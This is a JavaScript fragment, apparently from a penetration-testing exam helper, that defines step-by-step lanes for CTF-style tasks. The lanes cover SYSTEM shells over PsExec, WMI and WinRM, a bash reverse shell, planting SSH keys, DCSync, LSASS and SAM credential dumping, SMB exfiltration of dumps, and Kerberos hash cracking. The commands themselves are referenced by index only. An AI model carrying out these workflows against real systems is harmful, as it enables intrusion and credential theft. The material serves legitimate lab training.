      launcherSub = 'Choose how to get on host (WMI, PsExec, Enable RDP, or Enable WinRM) or dump the flag remotely.';
      if (needsBothFlagsOnHost) {
        callout = {
          kind: 'highlight',
          title: localFlagRemoteOnly
            ? 'User Flag Was Grabbed Remotely - Capture Both User + Root Flags On-Host!'
            : 'Capture Both User + Root Flags On-Host in One Shot!',
          body: localFlagRemoteOnly
            ? 'Because user.txt was read remotely over SMB without an interactive shell, Step 3 in every "Get On Host" path below automatically captures BOTH user.txt and root.txt alongside whoami, hostname, and ipconfig in one exam-ready frame.'
            : 'Neither flag has been captured on-host yet. Step 3 in every "Get On Host" path below automatically captures BOTH user.txt and root.txt alongside whoami, hostname, and ipconfig in one command.'
        };
      }
      var onHostProofCmdIdx = needsBothFlagsOnHost
        ? ((localPathKnown && rootPathKnown) ? 28 : 24)
        : (rootPathKnown ? 27 : 21);
      var onHostPsProofCmdIdx = needsBothFlagsOnHost
        ? ((localPathKnown && rootPathKnown) ? 28 : 24)
        : (rootPathKnown ? 29 : 21);
      var onHostProofTitle = needsBothFlagsOnHost
        ? 'Capture Both User + Root Flags On-Host (whoami + ipconfig + Both Flags)'
        : 'Capture On-Host Root Proof (whoami + hostname + ipconfig + root.txt)';
      var onHostProofSub = needsBothFlagsOnHost
        ? 'Prints whoami, hostname, ipconfig, user.txt, and root.txt together in one terminal frame.'
        : 'Prints whoami, hostname, ipconfig, and root.txt together in one terminal frame.';

      rawGroups = [
        {
          id: 'onhost',
          icon: 'host',
          label: 'Get On Host & Capture Proof (Recommended)',
          lanes: [
            {
              id: 'psexec-shell',
              label: 'PsExec SYSTEM Shell (impacket-psexec)',
              portLabel: 'Port 445',
              doneWhen: function () { return rootFlagOnHost && (!needsBothFlagsOnHost || localFlagOnHost); },
              steps: [
                {
                  title: 'Connect via PsExec Interactive SYSTEM Shell',
                  sub: 'Opens a full interactive NT AUTHORITY\\SYSTEM cmd.exe pipe over SMB port 445.',
                  cmdIndex: useDaHash ? 16 : 15,
                  ignoreSettled: true,
                  doneWhen: function () { return hasFact('access.system') && hasWinShell; }
                },
                {
                  title: 'Locate User & Root Flag Paths Across Desktops',
                  sub: 'Sweeps C:\\Users\\*\\Desktop for user.txt and root.txt in under 1 second.',
                  cmdIndex: 23,
                  doneWhen: function () { return rootPathKnown && (!needsBothFlagsOnHost || localPathKnown); }
                },
                {
                  title: onHostProofTitle,
                  sub: onHostProofSub,
                  cmdIndex: onHostProofCmdIdx,
                  doneWhen: function () { return rootFlagOnHost; }
                }
              ]
            },
            {
              id: 'wmi-shell',
              label: 'WMI Shell (impacket-wmiexec)',
              portLabel: 'Ports 135 / 445',
              doneWhen: function () { return rootFlagOnHost && (!needsBothFlagsOnHost || localFlagOnHost); },
              steps: [
                {
                  title: 'Connect via WMI Semi-Interactive Shell',
                  sub: 'Spawns a semi-interactive C:\\> prompt over WMI/SMB (works when WinRM 5985 & RDP 3389 are closed).',
                  cmdIndex: useDaHash ? 14 : 13,
                  ignoreSettled: true,
                  doneWhen: function () { return hasWinShell; }
                },
                {
                  title: 'Locate User & Root Flag Paths Across Desktops',
                  sub: 'Sweeps C:\\Users\\*\\Desktop for user.txt and root.txt in under 1 second.',
                  cmdIndex: 23,
                  doneWhen: function () { return rootPathKnown && (!needsBothFlagsOnHost || localPathKnown); }
                },
                {
                  title: onHostProofTitle,
                  sub: onHostProofSub,
                  cmdIndex: onHostProofCmdIdx,
                  doneWhen: function () { return rootFlagOnHost; }
                }
              ]
            },
            {
              id: 'enable-rdp',
              label: 'Enable RDP -> Connect over RDP',
              portLabel: '445 -> 3389',
              doneWhen: function () { return rootFlagOnHost && (!needsBothFlagsOnHost || localFlagOnHost); },
              steps: [
                {
                  title: 'Enable RDP, Group Access & Firewall Rule Remotely',
                  sub: 'Enables Terminal Services, opens firewall port 3389, and adds your user to Remote Desktop Users.',
                  cmdIndex: useDaHash ? 19 : 18,
                  ignoreSettled: true,
                  alreadyOpenWhen: function () { return rdpOpen && !hasFact('host.rdp_enabled'); },
                  alreadyOpenBadge: 'Port 3389 Open',
                  doneWhen: function () { return hasFact('host.rdp_enabled'); }
                },
                {
                  title: 'Connect over RDP with FreeRDP (xfreerdp)',
                  sub: 'Launches an interactive Administrator RDP desktop session (supports Pass-the-Hash via /pth).',
                  cmdIndex: 12,
                  ignoreSettled: true,
                  doneWhen: function () { return hasFact('rdp.authenticated'); }
                },
                {
                  title: onHostProofTitle,
                  sub: 'Run inside cmd.exe on the RDP desktop and paste the output (or screenshot) back.',
                  cmdIndex: onHostProofCmdIdx,
                  doneWhen: function () { return rootFlagOnHost; }
                }
              ]
            },
            {
              id: 'enable-winrm',
              label: 'Enable WinRM -> Connect over WinRM',
              portLabel: '445 -> 5985',
              doneWhen: function () { return rootFlagOnHost && (!needsBothFlagsOnHost || localFlagOnHost); },
              steps: [
                {
                  title: 'Enable WinRM & Firewall Rule Remotely',
                  sub: 'Runs winrm quickconfig -q and opens port 5985 on the Windows firewall.',
                  cmdIndex: useDaHash ? 19 : 18,
                  ignoreSettled: true,
                  alreadyOpenWhen: function () { return winrmOpen && !hasFact('host.winrm_enabled'); },
                  alreadyOpenBadge: 'Port 5985 Open',
                  doneWhen: function () { return hasFact('host.winrm_enabled'); }
                },
                {
                  title: 'Connect over WinRM with Evil-WinRM',
                  sub: 'Opens an interactive PowerShell session over port 5985.',
                  cmdIndex: useDaHash ? 11 : 10,
                  ignoreSettled: true,
                  doneWhen: function () { return hasFact('winrm.authenticated'); }
                },
                {
                  title: onHostProofTitle,
                  sub: onHostProofSub,
                  cmdIndex: onHostPsProofCmdIdx,
                  doneWhen: function () { return rootFlagOnHost; }
                }
              ]
            }
          ]
        },
        {
          id: 'remote',
          icon: 'zap',
          label: 'Remote Flag Grab (From Kali)',
          lanes: [
            {
              id: 'remote-smb',
              label: 'Search & Dump via SMB',
              portLabel: 'Port 445',
              doneWhen: function () { return rootFlagCaptured; },
              steps: [
                {
                  title: 'Search Flag Remotely over SMB',
                  sub: 'Sweeps all user profile Desktops for root.txt / proof.txt over SMB.',
                  cmdIndex: useDaHash ? 0 : 4,
                  doneWhen: function () { return rootPathKnown; }
                },
                {
                  title: 'Dump Flag Remotely over SMB',
                  sub: 'Reads the located root flag directly over SMB from Kali.',
                  cmdIndex: useDaHash ? 5 : 8,
                  doneWhen: function () { return rootFlagCaptured; }
                }
              ]
            },
            {
              id: 'remote-wmi',
              label: 'Search & Dump via WMI',
              portLabel: 'Port 135',
              doneWhen: function () { return rootFlagCaptured; },
              steps: [
                {
                  title: 'Search Flag Remotely over WMI',
                  sub: 'Sweeps user Desktops for root.txt / proof.txt over WMI without creating an SMB service.',
                  cmdIndex: useDaHash ? 2 : 3,
                  doneWhen: function () { return rootPathKnown; }
                },
                {
                  title: 'Dump Flag Remotely over WMI',
                  sub: 'Reads the located root flag over WMI.',
                  cmdIndex: useDaHash ? 9 : 7,
                  doneWhen: function () { return rootFlagCaptured; }
                }
              ]
            },
            {
              id: 'remote-winrm',
              label: 'Search & Dump via WinRM',
              portLabel: 'Port 5985',
              doneWhen: function () { return rootFlagCaptured; },
              lockedWhen: function () { return !winrmOpen; },
              lockBadge: 'Port 5985 Closed',
              lockReason: 'Port 5985 (WinRM) is closed unless enabled first. Use SMB or WMI above, or Enable WinRM in Get On Host.',
              steps: [
                {
                  title: 'Search Flag Remotely over WinRM',
                  sub: 'Searches C:\\Users for root.txt over WinRM.',
                  cmdIndex: 1,
                  doneWhen: function () { return rootPathKnown; }
                },
                {
                  title: 'Dump Flag Remotely over WinRM',
                  sub: 'Reads the located root flag over WinRM.',
                  cmdIndex: 6,
                  doneWhen: function () { return rootFlagCaptured; }
                }
              ]
            }
          ]
        }
      ];
    } else if (id === 'flag-hunt-linux' || id === 'flag-hunt-root-linux') {
      var isRootLin = id === 'flag-hunt-root-linux';
      var linFlagDone = isRootLin ? rootFlagCaptured : localFlagCaptured;
      var linPathDone = isRootLin ? rootPathKnown : localPathKnown;
      if (isRootLin && needsBothFlagsOnHost) {
        callout = {
          kind: 'highlight',
          title: 'Capture Both User + Root Flags On-Host',
          body: 'Step 2 below can print both user.txt and root.txt alongside whoami, id, hostname, and ip addr in one frame.'
        };
      }
      rawGroups = [
        {
          id: 'onhost',
          icon: 'host',
          label: 'Get On Host & Capture Proof',
          lanes: [
            {
              id: 'in-shell-lin',
              label: 'Already in Shell · Locate & Proof',
              portLabel: 'Interactive Shell',
              doneWhen: function () { return linFlagDone; },
              steps: [
                {
                  title: 'One-Shot Find & Print Flag with Host Identity',
                  sub: 'Finds flag files across the filesystem and prints them alongside whoami, id, hostname, and IP.',
                  cmdIndex: 3,
                  doneWhen: function () { return linFlagDone || linPathDone; }
                },
                {
                  title: (isRootLin && needsBothFlagsOnHost && localPathKnown)
                    ? 'Capture Both User + Root Flags with Identity'
                    : 'Capture Clean Proof Frame (whoami + id + ip + cat flag)',
                  sub: 'Prints a clean proof frame for your report screenshot.',
                  cmdIndex: isRootLin ? ((needsBothFlagsOnHost && localPathKnown) ? 5 : 4) : 5,
                  doneWhen: function () { return linFlagDone; }
                }
              ]
            },
            {
              id: 'ssh-shell-lin',
              label: 'Connect via SSH -> Capture Proof',
              portLabel: 'Port 22',
              doneWhen: function () { return linFlagDone; },
              lockedWhen: function () { return !sshOpen; },
              lockBadge: 'Port 22 Closed',
              steps: [
                {
                  title: 'Connect Interactive SSH Session',
                  sub: 'Logs in directly over SSH port 22.',
                  cmdIndex: 0,
                  ignoreSettled: true,
                  doneWhen: function () { return hasLinShell && hasFact('ssh.authenticated'); }
                },
                {
                  title: 'Locate & Print Flag with Host Identity',
                  sub: 'Run inside your SSH session and paste the output back.',
                  cmdIndex: 3,
                  doneWhen: function () { return linFlagDone; }
                }
              ]
            },
            {
              id: 'upgrade-shell-lin',
              label: 'Authorize SSH Key / Reverse Shell',
              portLabel: 'Upgrade',
              doneWhen: function () { return linFlagDone; },
              steps: [
                {
                  title: 'Plant SSH Public Key in authorized_keys',
                  sub: 'Authorizes your Kali SSH key so you can log in with a full PTY over SSH.',
                  cmdIndex: 1,
                  ignoreSettled: true
                },
                {
                  title: 'Or Trigger Bash Reverse Shell to Listener',
                  sub: 'Sends an interactive bash shell to your Kali listener.',
                  cmdIndex: 2,
                  ignoreSettled: true
                },
                {
                  title: 'Capture On-Host Proof Inside Shell',
                  sub: 'Prints whoami, id, hostname, IP, and the flag.',
                  cmdIndex: 3,
                  doneWhen: function () { return linFlagDone; }
                }
              ]
            }
          ]
        },
        {
          id: 'remote',
          icon: 'zap',
          label: 'Remote SSH Grab (From Kali)',
          lanes: [
            {
              id: 'remote-ssh-lin',
              label: 'Locate & Read Remotely over SSH',
              portLabel: 'Port 22',
              doneWhen: function () { return linFlagDone; },
              lockedWhen: function () { return !sshOpen; },
              lockBadge: 'Port 22 Closed',
              steps: [
                {
                  title: 'Locate Flag Path Remotely over SSH',
                  sub: 'Searches for the flag file over SSH from Kali.',
                  cmdIndex: isRootLin ? 8 : 5,
                  doneWhen: function () { return linPathDone; }
                },
                {
                  title: 'Read Proof Remotely over SSH (nxc ssh -x)',
                  sub: 'Runs id, hostname, ip addr, and cat over SSH.',
                  cmdIndex: isRootLin ? 9 : 7,
                  doneWhen: function () { return linFlagDone; }
                }
              ]
            }
          ]
        }
      ];
    } else if (id === 'win-interactive-shell') {
      launcherSub = 'Select how you want to land an interactive session on the Windows host.';
      rawGroups = [
        {
          id: 'all',
          icon: 'terminal',
          label: 'Interactive Shell Transports',
          lanes: [
            {
              id: 'wmi-shell',
              label: 'WMI Shell (impacket-wmiexec)',
              portLabel: 'Ports 135 / 445',
              doneWhen: function () { return hasWinShell; },
              lockedWhen: function () { return !hasAdmin; },
              lockBadge: 'Needs Admin',
              steps: [
                {
                  title: 'Spawn Semi-Interactive WMI Shell',
                  sub: 'Reliable C:\\> prompt over WMI/SMB when WinRM (5985) and RDP (3389) are closed.',
                  cmdIndex: 3,
                  doneWhen: function () { return hasWinShell; }
                }
              ]
            },
            {
              id: 'psexec-shell',
              label: 'PsExec / SMBExec SYSTEM Shell',
              portLabel: 'Port 445',
              doneWhen: function () { return hasFact('access.system'); },
              lockedWhen: function () { return !hasAdmin; },
              lockBadge: 'Needs Admin',
              steps: [
                {
                  title: 'Spawn Direct SYSTEM Shell (impacket-psexec)',
                  sub: 'Creates a service over SMB 445 and drops into NT AUTHORITY\\SYSTEM.',
                  cmdIndex: 4,
                  doneWhen: function () { return hasFact('access.system'); }
                },
                {
                  title: 'Alternative: Stealthier SMBExec Shell',
                  sub: 'Spawns a SYSTEM shell over SMB without dropping a service binary.',
                  cmdIndex: 5,
                  doneWhen: function () { return hasFact('access.system'); }
                }
              ]
            },
            {
              id: 'enable-winrm',
              label: 'Enable & Connect WinRM (Evil-WinRM)',
              portLabel: 'Port 5985',
              doneWhen: function () { return hasFact('winrm.authenticated'); },
              lockedWhen: function () { return !hasAdmin && !winrmOpen; },
              lockBadge: 'Port 5985 Closed',
              steps: [
                {
                  title: 'Enable WinRM & Remote Management Group Remotely',
                  sub: 'Opens port 5985 and adds your account to Remote Management Users.',
                  cmdIndex: 6,
                  ignoreSettled: true,
                  alreadyOpenWhen: function () { return winrmOpen && !hasFact('host.winrm_enabled'); },
                  alreadyOpenBadge: 'Port 5985 Open',
                  doneWhen: function () { return hasFact('host.winrm_enabled'); }
                },
                {
                  title: 'Connect Interactive PowerShell (Evil-WinRM)',
                  sub: 'Full interactive PowerShell remoting session.',
                  cmdIndex: useNtHash ? 1 : 0,
                  doneWhen: function () { return hasFact('winrm.authenticated'); }
                }
              ]
            },
            {
              id: 'enable-rdp',
              label: 'Enable & Connect RDP (xfreerdp)',
              portLabel: 'Port 3389',
              doneWhen: function () { return hasFact('rdp.authenticated'); },
              lockedWhen: function () { return !hasAdmin && !rdpOpen; },
              lockBadge: 'Port 3389 Closed',
              steps: [
                {
                  title: 'Enable RDP & Remote Desktop Users Group Remotely',
                  sub: 'Enables Terminal Services, opens port 3389, and grants group access.',
                  cmdIndex: 6,
                  ignoreSettled: true,
                  alreadyOpenWhen: function () { return rdpOpen && !hasFact('host.rdp_enabled'); },
                  alreadyOpenBadge: 'Port 3389 Open',
                  doneWhen: function () { return hasFact('host.rdp_enabled'); }
                },
                {
                  title: 'Launch Interactive RDP Desktop (xfreerdp)',
                  sub: 'Connects to the remote Windows desktop (supports Pass-the-Hash via /pth).',
                  cmdIndex: 2,
                  doneWhen: function () { return hasFact('rdp.authenticated'); }
                }
              ]
            }
          ]
        }
      ];
    } else if (id === 'fix-no-tty') {
      launcherSub = 'Upgrade your dumb reverse/web shell into an interactive PTY so sudo, su, and ssh work.';
      rawGroups = [
        {
          id: 'all',
          icon: 'terminal',
          label: 'PTY Shell Upgrade',
          lanes: [
            {
              id: 'python-pty',
              label: 'Python3 PTY Upgrade + Raw Terminal Stabilization',
              portLabel: '2-Step Sequence',
              doneWhen: function () { return hasFact('advice.tty'); },
              steps: [
                {
                  title: 'Spawn Interactive PTY on Target',
                  sub: 'Allocates a pseudo-terminal inside your current shell (or use script -qc /bin/bash /dev/null).',
                  cmdIndex: 0
                },
                {
                  title: 'Stabilize Terminal (Raw Mode + Foreground + TERM)',
                  sub: 'Background with Ctrl-Z, set Kali terminal to raw mode, and restore tab-completion & Ctrl-C safety.',
                  cmdIndex: 1
                }
              ]
            }
          ]
        }
      ];
    } else if (id === 'lateral-exec' || id === 'own-domain-pth') {
      var isPthMove = id === 'own-domain-pth';
      launcherSub = 'Choose between one-shot remote command execution or spawning an interactive shell.';
      rawGroups = [
        {
          id: 'all',
          icon: 'zap',
          label: 'Execution & Shell Options',
          lanes: isPthMove ? [
            {
              id: 'pth-oneshot',
              label: 'Validate & Run Command (nxc smb)',
              portLabel: 'Port 445',
              steps: [
                { title: 'Confirm Domain Admin (Pwn3d!)', sub: 'Validates the dumped Administrator hash over SMB.', cmdIndex: 0 },
                { title: 'Execute Remote Command via SMB', sub: 'Runs a command as Administrator without spawning a full shell.', cmdIndex: 1 }
              ]
            },
            {
              id: 'pth-psexec',
              label: 'Interactive SYSTEM Shell (PsExec)',
              portLabel: 'Port 445',
              steps: [
                { title: 'Spawn SYSTEM Shell via Pass-the-Hash', sub: 'Opens an interactive shell using impacket-psexec.', cmdIndex: 2 }
              ]
            },
            {
              id: 'pth-winrm',
              label: 'Interactive WinRM Shell (Evil-WinRM)',
              portLabel: 'Port 5985',
              lockedWhen: function () { return !winrmOpen; },
              lockBadge: 'Port 5985 Closed',
              steps: [
                { title: 'Connect Evil-WinRM with NT Hash', sub: 'Opens an interactive PowerShell session over port 5985.', cmdIndex: 3 }
              ]
            }
          ] : (function () {
            var hasLatAdmin = hasFact('access.admin') || hasFact('access.system') || hasFact('access.admin_share') || hasAdmin;
            var latWinrmRefuted = !hasFact('winrm.authenticated') && !hasFact('access.admin') && !hasFact('access.system') && Array.isArray(facts && facts.facts) && facts.facts.some(function (f) {
              if (!f || !f.value) return false;
              if (String(f.value.service || '').toLowerCase() !== 'winrm') return false;
              return (f.kind === 'credential.validation' && (f.state === 'refuted' || f.value.outcome === 'rejected'))
                || (f.kind === 'blocker.logon_failure' && f.state === 'supported');
            });
            return [
              {
                id: 'lat-smb-exec',
                label: 'One-Shot Remote Command (nxc)',
                portLabel: 'Ports 445 / 135',
                lockedWhen: function () { return !hasLatAdmin; },
                lockBadge: 'Requires Local Admin',
                steps: [
                  { title: 'Validate Admin Access (Pwn3d!)', sub: 'Confirms local admin rights on the target.', cmdIndex: 0 },
                  { title: 'Execute Command over SMB/WMI', sub: 'Runs your command remotely without logging in interactively.', cmdIndex: 1 }
                ]
              },
              {
                id: 'lat-wmiexec',
                label: 'WMI Interactive Shell (impacket-wmiexec)',
                portLabel: 'Ports 135 / 445',
                lockedWhen: function () { return !hasLatAdmin; },
                lockBadge: 'Requires Local Admin',
                steps: [
                  { title: 'Spawn Semi-Interactive WMI Shell', sub: 'Stealthier C:\\> shell without creating a Windows service.', cmdIndex: 11 }
                ]
              },
              {
                id: 'lat-psexec',
                label: 'PsExec SYSTEM Shell (impacket-psexec)',
                portLabel: 'Port 445',
                lockedWhen: function () { return !hasLatAdmin; },
                lockBadge: 'Requires Local Admin',
                steps: [
                  { title: 'Spawn Service-Based SYSTEM Shell', sub: 'Drops into NT AUTHORITY\\SYSTEM over SMB.', cmdIndex: useNtHash ? 9 : 8 }
                ]
              },
              {
                id: 'lat-winrm',
                label: 'WinRM Interactive Shell (Evil-WinRM)',
                portLabel: 'Port 5985',
                lockedWhen: function () { return !winrmOpen || latWinrmRefuted; },
                lockBadge: latWinrmRefuted ? 'WinRM Rejected' : 'Port 5985 Closed',
                steps: [
                  { title: 'Connect Interactive Evil-WinRM Session', sub: 'Full PowerShell session when port 5985 is open.', cmdIndex: 7 }
                ]
              }
            ];
          })()
        }
      ];
    } else if (id === 'dcsync' || id === 'dump-secrets' || id === 'lsass-dump-onbox') {
      launcherSub = 'Select your preferred credential extraction method based on your privileges and OPSEC needs.';
      if (id === 'dcsync') {
        rawGroups = [
          {
            id: 'all',
            icon: 'key',
            label: 'DCSync Replication Methods',
            lanes: [
              {
                id: 'dcsync-impacket',
                label: 'impacket-secretsdump (Recommended)',
                portLabel: 'Works for ACL & Admin',
                doneWhen: function () { return hasFact('loot.ntds') || hasFact('hash.krbtgt'); },
                steps: [
                  { title: 'Full Domain DRSUAPI Sync (-just-dc)', sub: 'Replicates all domain NTLM hashes without requiring ADMIN$ share access.', cmdIndex: 1 },
                  { title: 'Or Target Single Account (-just-dc-user)', sub: 'Faster, quieter replication of just the Administrator account.', cmdIndex: 2 }
                ]
              },
              {
                id: 'dcsync-nxc',
                label: 'NetExec --ntds',
                portLabel: 'Requires Local Admin',
                doneWhen: function () { return hasFact('loot.ntds') || hasFact('hash.krbtgt'); },
                steps: [
                  { title: 'Dump NTDS.dit via NetExec SMB', sub: 'One-liner DRSUAPI dump when your account holds Local Admin (Pwn3d!).', cmdIndex: 0 }
                ]
              },
              {
                id: 'dcsync-mimikatz',
                label: 'On-Host Mimikatz lsadump::dcsync',
                portLabel: 'In-Session',
                doneWhen: function () { return hasFact('loot.ntds') || hasFact('hash.krbtgt'); },
                steps: [
                  { title: 'Run lsadump::dcsync Inside Windows Session', sub: 'Replicates the Administrator hash from an on-host shell running as the rights-holder.', cmdIndex: 3 }
                ]
              }
            ]
          }
        ];
      } else if (id === 'dump-secrets') {
        rawGroups = [
          {
            id: 'all',
            icon: 'key',
            label: 'Credential Harvesting Lanes',
            lanes: [
              {
                id: 'dump-sam-lsa',
                label: 'Remote SAM + LSA Secrets',
                portLabel: 'Port 445',
                steps: [
                  { title: 'Dump Local SAM, LSA & LSASS via NetExec', sub: 'Extracts local account hashes, LSA secrets, and LSASS credentials over SMB.', cmdIndex: 0 },
                  { title: 'Full Remote Dump via impacket-secretsdump', sub: 'Dumps SAM, LSA, and cached domain logon hashes in one pass.', cmdIndex: 8 }
                ]
              },
              {
                id: 'dump-lsassy',
                label: 'Remote LSASS Memory (lsassy)',
                portLabel: 'Port 445',
                steps: [
                  { title: 'Extract Active Logon Sessions Remotely (-M lsassy)', sub: 'Dumps LSASS memory remotely over SMB and parses logon credentials without touching mimikatz on disk.', cmdIndex: 2 }
                ]
              },
              {
                id: 'dump-ntds-dc',
                label: 'Domain Controller NTDS Dump',
                portLabel: 'DRSUAPI',
                steps: [
                  { title: 'Dump Full Domain NTDS via NetExec', sub: 'Replicates all domain hashes on a Domain Controller.', cmdIndex: 1 },
                  { title: 'Or Extract Single Administrator Hash', sub: 'Targets only the Administrator account via secretsdump.', cmdIndex: 10 }
                ]
              },
              {
                id: 'dump-onhost-mimi',
                label: 'On-Host Registry Hives, comsvcs.dll & Mimikatz',
                portLabel: 'In-Session',
                steps: [
                  { title: 'Save SAM, SYSTEM & SECURITY Hives (reg.exe)', sub: 'Built-in zero-staging registry hive export for offline parsing.', cmdIndex: 5 },
                  { title: 'Dump LSASS via Built-In comsvcs.dll', sub: 'Creates C:\\Windows\\Temp\\lsass.dmp using native rundll32.', cmdIndex: 6 },
                  { title: 'Extract Logon Passwords & SAM with Mimikatz', sub: 'One-liner for live LSASS logon sessions, SAM hashes, and LSA secrets.', cmdIndex: 7 }
                ]
              }
            ]
          }
        ];
      } else {
        rawGroups = [
          {
            id: 'all',
            icon: 'key',
            label: 'On-Box LSASS Dump Lanes',
            lanes: [
              {
                id: 'lsass-comsvcs',
                label: 'Built-In LOLBin (comsvcs.dll -> pypykatz)',
                portLabel: 'No Upload Needed',
                steps: [
                  { title: 'Get LSASS Process ID', sub: 'Finds the PID of lsass.exe required by MiniDump.', cmdIndex: 0 },
                  { title: 'Dump LSASS Memory with comsvcs.dll', sub: 'Uses native rundll32 comsvcs.dll MiniDump to write lsass.dmp.', cmdIndex: 1 },
                  { title: 'Parse Dump Offline on Kali with pypykatz', sub: 'Extracts NTLM hashes, Kerberos tickets, and cleartext passwords.', cmdIndex: 4 }
                ]
              },
              {
                id: 'lsass-procdump',
                label: 'Sysinternals ProcDump -> SMB Exfil',
                portLabel: 'AV Bypass Fallback',
                steps: [
                  { title: 'Dump LSASS with procdump.exe', sub: 'Creates lsass.dmp using signed Sysinternals binary.', cmdIndex: 2 },
                  { title: 'Start SMB Server on Kali to Catch Dump', sub: 'Exfiltrate lsass.dmp over SMB.', cmdIndex: 3 },
                  { title: 'Parse Dump Offline with pypykatz', sub: 'Extracts all logon sessions on Kali.', cmdIndex: 4 }
                ]
              }
            ]
          }
        ];
      }
    } else if (category === 'hash-cracking') {
      launcherSub = 'Pick your preferred cracking engine (Hashcat GPU/CPU vs. John the Ripper auto-format).';
      if (id === 'crack-tgs' || id === 'crack-kerberoast') {
        var isAdTgs = id === 'crack-tgs';
        rawGroups = [
          {
            id: 'all',
            icon: 'key',
            label: 'Cracking Engine & Ticket Type',
            lanes: [
              {
                id: 'tgs-hashcat-rc4',
                label: 'Hashcat RC4-HMAC (-m 13100)',
                portLabel: 'Standard TGS',
                steps: isAdTgs ? [
                  { title: 'Crack Kerberoast Ticket with Hashcat (-m 13100)', sub: 'Standard RC4-HMAC TGS ticket cracking with rockyou.', cmdIndex: 0 },
                  { title: 'Display Cracked Plaintext (--show)', sub: 'Prints already-cracked user:password pairs from the potfile.', cmdIndex: 1 }
                ] : [
                  { title: 'Crack Kerberoast Ticket with Hashcat (-m 13100)', sub: 'Standard RC4-HMAC TGS ticket cracking.', cmdIndex: 0 }
                ]
              },
              {
                id: 'tgs-john',
                label: 'John the Ripper (Zero-Guesswork)',
                portLabel: 'Auto-Detects Format',
                steps: [
                  { title: 'Crack Ticket with John the Ripper', sub: 'Automatically detects $krb5tgs$ etype without needing mode numbers.', cmdIndex: isAdTgs ? 2 : 1 }
                ]
              },
              {
                id: 'tgs-hashcat-aes',
                label: 'Hashcat AES-128 / AES-256',
                portLabel: '-m 19600 / 19700',
                steps: isAdTgs ? [
                  { title: 'Crack AES-128 Ticket (-m 19600)', sub: 'Use when ticket header starts with $krb5tgs$17$.', cmdIndex: 3 },
                  { title: 'Crack AES-256 Ticket (-m 19700)', sub: 'Use when ticket header starts with $krb5tgs$18$.', cmdIndex: 4 }
                ] : [
                  { title: 'Crack AES-256 Ticket (-m 19700)', sub: 'Use when ticket header starts with $krb5tgs$18$.', cmdIndex: 2 },
                  { title: 'Crack AES-128 Ticket (-m 19600)', sub: 'Use when ticket header starts with $krb5tgs$17$.', cmdIndex: 3 }
                ]
              }
            ]
          }
        ];
      } else if (id === 'crack-asrep' || id === 'crack-asrep-offline') {
        var isAdAsrep = id === 'crack-asrep';
        rawGroups = [
          {
            id: 'all',
            icon: 'key',
            label: 'Cracking Engine',
            lanes: [
              {
                id: 'asrep-hashcat',
                label: 'Hashcat AS-REP (-m 18200)',
                portLabel: 'Fastest',
                steps: isAdAsrep ? [
                  { title: 'Crack AS-REP Hash with Hashcat (-m 18200)', sub: 'Cracks $krb5asrep$ hashes against your wordlist.', cmdIndex: 0 },
                  { title: 'Inspect Potfile Plaintext (--show)', sub: 'Prints cracked credentials from the potfile.', cmdIndex: 1 }
                ] : [
                  { title: 'Crack AS-REP Hash with Hashcat (-m 18200)', sub: 'Cracks $krb5asrep$ hashes against rockyou.', cmdIndex: 0 }
                ]
              },
              {
                id: 'asrep-john',
                label: 'John the Ripper (krb5asrep)',
                portLabel: 'Auto-Detects',
                steps: [
                  { title: 'Crack AS-REP Hash with John', sub: 'Automatically recognizes krb5asrep format.', cmdIndex: isAdAsrep ? 2 : 1 }
                ]
              }
            ]
          }
        ];
      } else {
        var isNtlm = id === 'crack-ntlm';
        rawGroups = [
          {
            id: 'all',
            icon: 'key',
            label: 'Hash Mode Options',
            lanes: [
              {
                id: 'crack-primary',
                label: isNtlm ? 'NTLM Hash (-m 1000)' : 'NetNTLMv2 Hash (-m 5600)',
                portLabel: 'Standard',
                steps: [
                  { title: isNtlm ? 'Crack NTLM Hash (-m 1000)' : 'Crack NetNTLMv2 Response (-m 5600)', sub: 'Runs dictionary attack against rockyou.txt.', cmdIndex: 0 }
                ]
              },
              {
                id: 'crack-legacy',
                label: isNtlm ? 'Legacy LM Half (-m 3000)' : 'Legacy NetNTLMv1 (-m 5500)',
                portLabel: 'Fallback',
                steps: [
                  { title: isNtlm ? 'Crack Legacy LM Hash (-m 3000)' : 'Crack NetNTLMv1 Response (-m 5500)', sub: 'Use when legacy protocol/hash format is present.', cmdIndex: 1 }
                ]
              }
            ]
          }
        ];
      }
    } else if (category === 'enum-staging') {
      launcherSub = 'Choose between built-in living-off-the-land commands, automated script staging, or remote collection.';
      if (id === 'windows-enum') {
        rawGroups = [
          {
            id: 'all',
            icon: 'folder',
            label: 'Windows Enumeration Lanes',
            lanes: [
              {
                id: 'win-enum-builtin',
                label: 'Built-In Commands (No Upload)',
                portLabel: 'In-Session',
                steps: [
                  { title: 'Full Built-In PowerShell Privesc Sweep', sub: 'Enumerates privileges, root directories, installed software keys, services, and network state.', cmdIndex: 0 },
                  { title: 'Check Privileges, Patch Level & Local Admins', sub: 'Runs whoami /all, systeminfo, and net localgroup administrators.', cmdIndex: 2 },
                  { title: 'Check Stored Credentials & Autologon Registry', sub: 'Checks cmdkey /list and Winlogon registry secrets.', cmdIndex: 3 },
                  { title: 'Read PowerShell Console History', sub: 'Inspects PSReadLine history for saved passwords and commands.', cmdIndex: 4 }
                ]
              },
              {
                id: 'win-enum-winpeas',
                label: 'Stage & Run winPEASx64.exe',
                portLabel: 'Automated Sweep',
                steps: [
                  { title: 'Download & Execute winPEAS from Kali HTTP Server', sub: 'Fetches winPEASx64.exe via certutil and runs a full local privesc sweep.', cmdIndex: 1 }
                ]
              },
              {
                id: 'win-enum-remote',
                label: 'Remote One-Liner from Kali (WinRM)',
                portLabel: 'Port 5985',
                lockedWhen: function () { return !winrmOpen; },
                lockBadge: 'Port 5985 Closed',
                steps: [
                  { title: 'Run PowerShell Triage Remotely via NetExec WinRM (-X)', sub: 'Collects privileges, local admins, root folders, services, and network state over WinRM PowerShell.', cmdIndex: 5 },
                  { title: 'Run CMD Triage Remotely via NetExec SMB (-x)', sub: 'Collects privileges, network interfaces, systeminfo, local admins, and cmdkey over SMB.', cmdIndex: 6 }
                ]
              }
            ]
          }
        ];
      } else if (id === 'linux-enum') {
        rawGroups = [
          {
            id: 'all',
            icon: 'folder',
            label: 'Linux Enumeration Lanes',
            lanes: [
              {
                id: 'lin-enum-builtin',
                label: 'Built-In Fast Triage (No Upload)',
                portLabel: 'In-Session',
                steps: [
                  { title: 'Check Sudo Rights, Identity & Shell Accounts', sub: 'Runs sudo -l, id, and lists shell-enabled users in /etc/passwd.', cmdIndex: 1 },
